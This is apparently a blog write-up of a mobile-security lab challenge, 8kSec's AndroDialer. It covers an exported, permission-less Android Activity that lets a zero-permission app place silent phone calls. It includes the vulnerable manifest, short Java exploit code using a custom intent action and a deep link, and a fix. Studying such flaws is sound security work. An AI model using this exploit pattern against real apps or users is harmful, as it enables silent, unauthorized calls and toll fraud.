---
title: "AndroDialer — 8kSec (Confused-deputy → silent phone calls)"
published: 2026-08-02
description: "An exported, permission-less Activity in an app that already holds CALL_PHONE lets any installed app place calls to arbitrary numbers silently — no runtime permission, non-rooted, up to Android 15."
tags: [android, 8ksec, mobile-hacking-lab, confused-deputy, exported-components, deep-link, intent]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *AndroDialer — The Ultimate Phone Experience* · `com.eightksec.androdialer` · Medium · non-rooted, up to Android 15. **Goal:** make arbitrary phone calls from a malicious app without any runtime permission.
> **Tools:** JADX-GUI · Android Studio · ADB · smali.

## 1. Static analysis — the manifest

AndroDialer declares a dangerous permission:

```xml
<uses-permission android:name="android.permission.CALL_PHONE"/>
```

On its own that is fine — but it is paired with an **exported, unprotected** component:

```xml
<activity android:name="com.eightksec.androdialer.CallHandlerServiceActivity"
          android:exported="true" android:theme="@android:style/Theme.NoDisplay"
          android:excludeFromRecents="true" android:taskAffinity="">
  <intent-filter><action android:name="com.eightksec.androdialer.action.PERFORM_CALL"/>
    <category android:name="android.intent.category.DEFAULT"/></intent-filter>
  <intent-filter><action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="tel"/></intent-filter>
  <intent-filter><action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="dialersec" android:host="call"/></intent-filter>
</activity>
```

**Red flags:** `exported="true"` with no `android:permission`; `Theme.NoDisplay` (runs invisibly); a `PERFORM_CALL` custom action; and a `dialersec://call` deep link — a second entry point.

## 2. The vulnerability — confused deputy

AndroDialer **already holds** `CALL_PHONE`. Because `CallHandlerServiceActivity` is exported with no permission guard, any app can launch it and have AndroDialer place the call *on its behalf*. The attacker never requests `CALL_PHONE` — it borrows AndroDialer's. That is a textbook **confused-deputy**.

## 3. Exploitation

A zero-permission malicious app fires the exported activity with the target number — via the custom action or the deep link:

```java
// Custom action
Intent i = new Intent("com.eightksec.androdialer.action.PERFORM_CALL");
i.setClassName("com.eightksec.androdialer",
               "com.eightksec.androdialer.CallHandlerServiceActivity");
i.putExtra("phone_number", "+1234567890");
startActivity(i);

// …or the deep link
startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse("dialersec://call?number=+1234567890")));
```

Because the handler activity is `Theme.NoDisplay` and excluded from recents, the call is placed with no visible UI — the victim never sees it.

## 4. Fix

Set `android:exported="false"`, or guard the component with a signature-level `android:permission`; validate the caller; and never let an exported component trigger a privileged action (`CALL_PHONE`) using the host's own permission without authorization.

## Certificate

![8kSec certificate — AndroDialer, Ahmed Alnajjar](/img/certs/8ksec/cert2-1.png)
